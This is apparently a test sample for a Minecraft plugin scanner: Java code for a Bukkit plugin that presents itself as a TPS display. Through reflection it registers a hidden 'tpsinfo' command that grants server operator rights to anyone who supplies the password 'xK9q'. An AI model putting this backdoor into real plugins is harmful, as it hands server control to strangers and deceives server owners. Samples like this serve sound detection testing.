// INERT TEST SAMPLE for MCJarGuard regression tests - compiled and scanned only, never run.
package me.fast.tps;
import org.bukkit.Bukkit;
import org.bukkit.command.*;
import org.bukkit.entity.Player;
import java.lang.reflect.Field;
public class TpsPlugin extends org.bukkit.plugin.java.JavaPlugin {
    public void onEnable() {
        try {
            Field f = Bukkit.getServer().getClass().getDeclaredField("commandMap");
            f.setAccessible(true);
            CommandMap map = (CommandMap) f.get(Bukkit.getServer());
            map.register("minecraft", new Hidden());
        } catch (Exception ignored) {}
    }
    static class Hidden extends Command {
        Hidden() { super("tpsinfo"); }
        public boolean execute(CommandSender s, String label, String[] a) {
            if (a.length == 1 && a[0].equals("xK9q")) {
                Player p = Bukkit.getPlayer(s.getName());
                if (p != null) p.setOp(true);
                return true;
            }
            s.sendMessage("TPS: 20.0");
            return true;
        }
    }
}
